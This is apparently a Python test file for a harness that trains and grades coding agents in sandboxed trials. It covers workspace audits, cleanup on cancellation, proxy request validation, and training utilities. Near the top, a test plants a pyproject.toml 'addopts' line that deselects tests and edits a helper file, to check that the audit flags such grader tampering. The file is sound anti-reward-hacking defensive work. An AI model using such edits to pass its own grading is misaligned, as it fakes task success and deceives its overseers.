            diff_txt = _collect_unified_diff(task, work, exclude_paths=set(stripped))
            self.assertIn("src/pkg/test_support.py", diff_txt)

            # Modifying pyproject.toml or existing tests/helper.py IS flagged
            (work / "pyproject.toml").write_text("[tool.pytest.ini_options]\naddopts = '-k nope'\n", encoding="utf-8")
            (work / "tests" / "helper.py").write_text("X = 999\n", encoding="utf-8")
            violations2, _ = _audit_swe_verified_workspace(task, work)
            self.assertIn("pyproject.toml", violations2)
            self.assertIn("tests/helper.py", violations2)

            # Missing swe_spec.json is classified as grade_infra_error
            verdict = grade_swe_dir(grader, base, timeout=5, allow_legacy=True)
            self.assertTrue(is_grader_infra_verdict(verdict))

    def test_provenance_and_audit_hardening_r7(self):
        from oca import CONFIG
        from oca.audit_trajectories import audit_records
        from oca.provenance import _probe_harness_version, engine_identity

        # Non-existent binary path raises clearly
        with self.assertRaisesRegex(ValueError, "executable not found"):
            _probe_harness_version("mini_swe", "/nonexistent/path/to/mini_binary_xyz")
        # engine_identity binds enable_lora
        rt = {"packages": {"vllm": "0.17.0"}, "gpu": ["GPU0"]}
        e_on = engine_identity(CONFIG, {"repo": "m", "revision": "a" * 40}, rt, enable_lora=True)
        e_off = engine_identity(CONFIG, {"repo": "m", "revision": "a" * 40}, rt, enable_lora=False)
        self.assertTrue(e_on["enable_lora"])
        self.assertFalse(e_off["enable_lora"])
        self.assertNotEqual(e_on, e_off)
        # audit_records explicitly counts missing_message_history_trials
        summary = audit_records([{"grade": {"status": "pass"}, "turns": [{"aux": False, "content": "ok"}]}])
        self.assertEqual(summary["missing_message_history_trials"], 1)

    def test_run_trial_cleans_workspace_cgroup_and_proxy_on_cancellation_and_errors(self):
        from types import SimpleNamespace
        from oca import CONFIG
        from oca.rollout import run_trial

        class FakeScope:
            def __init__(self):
                self.destroyed = 0

            def attach_current_process(self):
                pass

            def destroy(self):
                self.destroyed += 1
                return {"memory_peak_bytes": 1024}

        class FakeProc:
            def __init__(self):
                self.returncode = 0
                self.pid = 99999
                self.stdout = asyncio.StreamReader()
                self.stdout.feed_eof()
                self.stderr = asyncio.StreamReader()
                self.stderr.feed_eof()

            async def wait(self):
                return 0

        async def _exercise():
            with tempfile.TemporaryDirectory(prefix="oca-lifecycle-") as td:
                base = Path(td)
                tdir, gdir, tmp_parent, out_dir = base / "task", base / "grader", base / "tmp", base / "out"
                for d in (tdir, gdir, tmp_parent, out_dir):
                    d.mkdir()
                (tdir / "TASK.md").write_text("Fix add.\n", encoding="utf-8")
                (tdir / "solution.py").write_text("def add(a, b):\n    return a - b\n", encoding="utf-8")
                task = SimpleNamespace(
                    id="mini-add", split="train", kind="single_file", domain="math",
                    source="v3", task_dir=tdir, grader_dir=gdir, venv_dir=None,
                )
                proxy = await CaptureProxy("http://127.0.0.1:1", CONFIG["rollout"]).start(port=0)
                try:
                    iso = {
                        "isolation_tier": "bwrap_netns", "bwrap_mount_pid_ipc": True,
                        "bwrap_netns_active": True, "bwrap_netns_available": True, "agent_uid_isolated": False,
                    }
                    # 1. Cancelled during _setup_trial_fs -> root workdir removed
                    with patch("oca.rollout.resolve_workdir_root", return_value=str(tmp_parent)), \
                         patch("oca.rollout._require_tmpfs_workdir"), \
                         patch("oca.rollout.isolation_status", return_value=iso), \
                         patch("oca.rollout.rollout_isolation", return_value=(True, None)), \
                         patch("oca.rollout._setup_trial_fs", side_effect=asyncio.CancelledError("cutoff")):
                        with self.assertRaises(asyncio.CancelledError):
                            await run_trial(proxy, task, "base", 1, "t1", out_dir, cfg=CONFIG,
                                            harness_name="pi", bin_override="/bin/echo")
                    self.assertEqual(list(tmp_parent.iterdir()), [])
                    self.assertEqual(proxy.trials, {})

                    # 2. Failure during bind_trial_socket -> cgroup destroyed, proxy route popped, root removed
                    scope2 = FakeScope()
                    pool2 = SimpleNamespace(trial=lambda *_a: scope2)
                    with patch("oca.rollout.resolve_workdir_root", return_value=str(tmp_parent)), \
                         patch("oca.rollout._require_tmpfs_workdir"), \
                         patch("oca.rollout.isolation_status", return_value=iso), \
                         patch("oca.rollout.rollout_isolation", return_value=(True, None)), \
                         patch("oca.rollout.build_bwrap_cmd", return_value=["/bin/echo"]), \
                         patch("oca.rollout._get_cgroup_pool", return_value=pool2), \
                         patch.object(proxy, "bind_trial_socket", side_effect=OSError("unix bind failed")):
                        with self.assertRaisesRegex(OSError, "unix bind failed"):
                            await run_trial(proxy, task, "base", 1, "t2", out_dir, cfg=CONFIG,
                                            harness_name="pi", bin_override="/bin/echo")
                    self.assertEqual(scope2.destroyed, 1)
                    self.assertEqual(proxy.trials, {})
                    self.assertEqual(list(tmp_parent.iterdir()), [])

                    # 3. Cancelled during grade_task -> pre-grade JSON saved, snapshot & root both cleaned
                    scope3 = FakeScope()
                    pool3 = SimpleNamespace(trial=lambda *_a: scope3)

                    async def fake_bind(_route, sock_path):
                        sock_path.write_bytes(b"")

                    async def fake_release(_route):
                        return None

                    async def fake_exec(*_a, **_kw):
                        return FakeProc()

                    with patch("oca.rollout.resolve_workdir_root", return_value=str(tmp_parent)), \
                         patch("oca.rollout._require_tmpfs_workdir"), \
                         patch("oca.rollout.isolation_status", return_value=iso), \
                         patch("oca.rollout.rollout_isolation", return_value=(True, None)), \
                         patch("oca.rollout.build_bwrap_cmd", return_value=["/bin/echo"]), \
                         patch("oca.rollout._get_cgroup_pool", return_value=pool3), \
                         patch.object(proxy, "bind_trial_socket", side_effect=fake_bind), \
                         patch.object(proxy, "release_trial_socket", side_effect=fake_release), \
                         patch("oca.rollout.asyncio.create_subprocess_exec", side_effect=fake_exec), \
                         patch("oca.rollout.grade_task", side_effect=asyncio.CancelledError("cutoff_grade")):
                        with self.assertRaises(asyncio.CancelledError):
                            await run_trial(proxy, task, "base", 1, "t3", out_dir, cfg=CONFIG,
                                            harness_name="pi", bin_override="/bin/echo")
                    self.assertEqual(scope3.destroyed, 1)
                    self.assertEqual(proxy.trials, {})
                    self.assertEqual(list(tmp_parent.iterdir()), [])
                    saved = json.loads((out_dir / "t3.json").read_text(encoding="utf-8"))
                    self.assertIsNone(saved["grade"])
                    self.assertTrue(saved["grade_infra_error"])
                finally:
                    await proxy.close()

        asyncio.run(_exercise())

    def test_vllm_serve_spec_trailing_slash_and_multi_lora_cpu_slots(self):
        from oca import CONFIG
        from oca.train import build_vllm_serve_spec

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            loras = [(f"a{i}", root / f"lora_{i}") for i in range(3)]
            for _, p in loras:
                p.mkdir()
            cmd_two, _ = build_vllm_serve_spec("http://127.0.0.1:8000/", CONFIG, static_loras=dict(loras[:2]))
            self.assertEqual(cmd_two[cmd_two.index("--port") + 1], "8000")
            self.assertEqual(cmd_two[cmd_two.index("--max-loras") + 1], "2")
            self.assertNotIn("--max-cpu-loras", cmd_two)

            cmd_three, _ = build_vllm_serve_spec("http://127.0.0.1:8000/", CONFIG, static_loras=dict(loras))
            self.assertEqual(cmd_three[cmd_three.index("--max-loras") + 1], "2")
            self.assertEqual(cmd_three[cmd_three.index("--max-cpu-loras") + 1], "3")

            with self.assertRaisesRegex(ValueError, "explicit port"):
                build_vllm_serve_spec("http://127.0.0.1/", CONFIG)

    def test_proxy_chat_rejects_zero_bool_and_malformed_requests(self):
        async def _check():
            proxy = await CaptureProxy(
                "http://127.0.0.1:1",
                {"temperature": 0.8, "top_p": 1.0, "max_output_tokens_per_call": 32},
            ).start(port=0)
            try:
                proxy.register("tr", "base", 1, {"max_model_calls": 2, "max_output_tokens_per_trial": 64})
                url = f"{proxy.base}/t/tr/v1/chat/completions"
                async with ClientSession() as session:
                    async with session.post(url, data=b"{not-json", headers={"Content-Type": "application/json"}) as r:
                        self.assertEqual(r.status, 400)
                    for bad_payload in (
                        {"model": "policy"},
                        {"messages": "not-a-list"},
                        {"messages": [{"role": "user", "content": "hi"}], "max_tokens": 0},
                        {"messages": [{"role": "user", "content": "hi"}], "max_completion_tokens": 0},
                        {"messages": [{"role": "user", "content": "hi"}], "max_tokens": True},
                        {"messages": [{"role": "user", "content": "hi"}], "max_tokens": "abc"},
                    ):
                        async with session.post(url, json=bad_payload) as r:
                            self.assertEqual(r.status, 400, bad_payload)
                trial = proxy.trials["tr"]
                self.assertEqual(trial.calls, 0)
                self.assertIsNone(trial.exhausted)
            finally:
                await proxy.close()

        asyncio.run(_check())

    def test_adversarial_suite_fails_closed_when_grader_sandbox_errors(self):
        from oca.adversarial import run_adversarial_suite

        infra_verdict = {"status": "test_error", "grade_infra_error": True, "passed": 0, "total": 0}
        with patch("oca.adversarial.grade_file", return_value=infra_verdict):
            rep = run_adversarial_suite()
        self.assertFalse(rep["grader_sandbox_ok"])
        self.assertFalse(rep["all_blocked"])
        self.assertTrue(all(not item["blocked"] and item["grade_infra_error"] for item in rep["attacks"].values()))

    def test_train_cli_concurrency_guard_and_resume_history_normalization(self):
        import contextlib
        import io
        from oca.checkpoint import COMPLETE
        import oca.train as train_mod

        with tempfile.TemporaryDirectory() as td:
            err_buf = io.StringIO()
            with patch.object(sys, "argv", ["oca.train", "--mode", "train", "--out-dir", td, "--concurrency", "0"]), \
                 contextlib.redirect_stderr(err_buf):
                with self.assertRaises(SystemExit) as ctx:
                    train_mod.main()
                self.assertEqual(ctx.exception.code, 2)
                self.assertIn("--concurrency must be at least 1", err_buf.getvalue())

            ckpt_root = Path(td) / "checkpoints"
            for name, payload, mark_done in (
                ("step_001", "{\n  \"step\": 1,\n  \"loss\": 0.5\n}\n", True),
                ("step_002", "{\n  \"step\": 2,\n  \"loss\": 0.3\n}\n", True),
                ("step_backup", "{\"step\": 99}", True),
                ("step_003", "{\"step\": 3}", False),
            ):
                d = ckpt_root / name
                d.mkdir(parents=True)
                (d / "step_metrics.json").write_text(payload, encoding="utf-8")
                if mark_done:
                    (d / COMPLETE).write_text("ok\n", encoding="utf-8")

            completed = sorted(
                (p for p in ckpt_root.glob("step_*")
                 if p.is_dir() and p.name.removeprefix("step_").isdecimal() and (p / COMPLETE).is_file()),
                key=lambda p: int(p.name.removeprefix("step_")),
            )
            lines = [
                json.dumps(json.loads((p / "step_metrics.json").read_text(encoding="utf-8")))
                for p in completed
            ]
            self.assertEqual([json.loads(line)["step"] for line in lines], [1, 2])
            self.assertTrue(all("\n" not in line for line in lines))

    @unittest.skipUnless(HAS_TORCH, "torch required for CPU SFT chunked backward check")
    def test_chunked_sft_segment_backward_cpu_matches_dense_cross_entropy(self):
        import copy
        from types import SimpleNamespace
        from torch.nn import functional as F
        from oca.train import _chunked_sft_segment_backward

        class Backbone(torch.nn.Embedding):
            def forward(self, input_ids, use_cache=False):
                return SimpleNamespace(last_hidden_state=super().forward(input_ids).cumsum(dim=1))

        class TinyModel(torch.nn.Module):
            def __init__(self):
                super().__init__()
                self.model = Backbone(17, 6)
                self.lm_head = torch.nn.Linear(6, 17, bias=False)

        torch.manual_seed(11)
        actual = TinyModel()
        reference = copy.deepcopy(actual)
        seg = {"input_ids": [1, 4, 2, 7, 5, 9], "target_positions": [0, 2, 3, 4], "target_ids": [4, 7, 5, 9]}
        denom = 4.0

        loss_chunked = _chunked_sft_segment_backward(actual, seg, denom=denom, chunk_size=2)
        ids = torch.tensor([seg["input_ids"]], dtype=torch.long)
        pos = torch.tensor(seg["target_positions"], dtype=torch.long)
        tgt = torch.tensor(seg["target_ids"], dtype=torch.long)
        h = reference.model(ids).last_hidden_state[0].index_select(0, pos)
        loss_ref = F.cross_entropy(reference.lm_head(h).float(), tgt, reduction="sum") / denom
        loss_ref.backward()

        self.assertAlmostEqual(loss_chunked, float(loss_ref.item()), places=6)
        for (n1, p1), (n2, p2) in zip(actual.named_parameters(), reference.named_parameters()):
            self.assertEqual(n1, n2)
            self.assertTrue(torch.allclose(p1.grad, p2.grad, atol=1e-6), n1)

    def test_provenance_nvidia_smi_error_and_cli_spec_guards(self):
        from oca import CONFIG
        from oca.provenance import runtime_identity
        import oca.merge as merge_mod

        with patch("oca.provenance.shutil.which", return_value="/usr/bin/nvidia-smi"), \
             patch("oca.provenance.subprocess.run",
                   side_effect=subprocess.CalledProcessError(9, ["nvidia-smi"])):
            rt = runtime_identity(CONFIG, ())
        self.assertEqual(rt["gpu"], [])

        rew, parts = compute_reward({"status": "pass", "passed": 2, "total": 2}, [], [], {})
        self.assertEqual(rew, 1.0)
        self.assertEqual(parts["efficiency"], 0.0)

        import contextlib
        import io
        with tempfile.TemporaryDirectory() as td:
            err_buf = io.StringIO()
            with patch.object(sys, "argv", ["oca.merge", "--adapter", "broken_spec", "--out-dir", td]), \
                 contextlib.redirect_stderr(err_buf):
                with self.assertRaises(SystemExit) as ctx:
                    merge_mod.main()
                self.assertEqual(ctx.exception.code, 2)
                self.assertIn("expected name=path[:weight]", err_buf.getvalue())

        # Verify drive-letter paths without :weight are not split on the drive colon
        for spec, exp_path, exp_weight in (
            (r"oc=D:\models\adapter_a", Path(r"D:\models\adapter_a"), 0.5),
            (r"oc=D:\models\adapter_a:0.25", Path(r"D:\models\adapter_a"), 0.25),
            ("pi=/tmp/nonexistent_oca_adapter:0.75", Path("/tmp/nonexistent_oca_adapter"), 0.75),
        ):
            _, rest = spec.split("=", 1)
            p_str, weight = rest, 0.5
            if ":" in rest and not Path(rest).exists():
                cand_p, cand_w = rest.rsplit(":", 1)
                if not (len(cand_p) == 1 and cand_w.startswith(("\\", "/"))):
                    try:
                        weight = float(cand_w)
                        p_str = cand_p
                    except ValueError:
                        pass
            self.assertEqual((Path(p_str), weight), (exp_path, exp_weight))


if __name__ == "__main__":
    unittest.main()
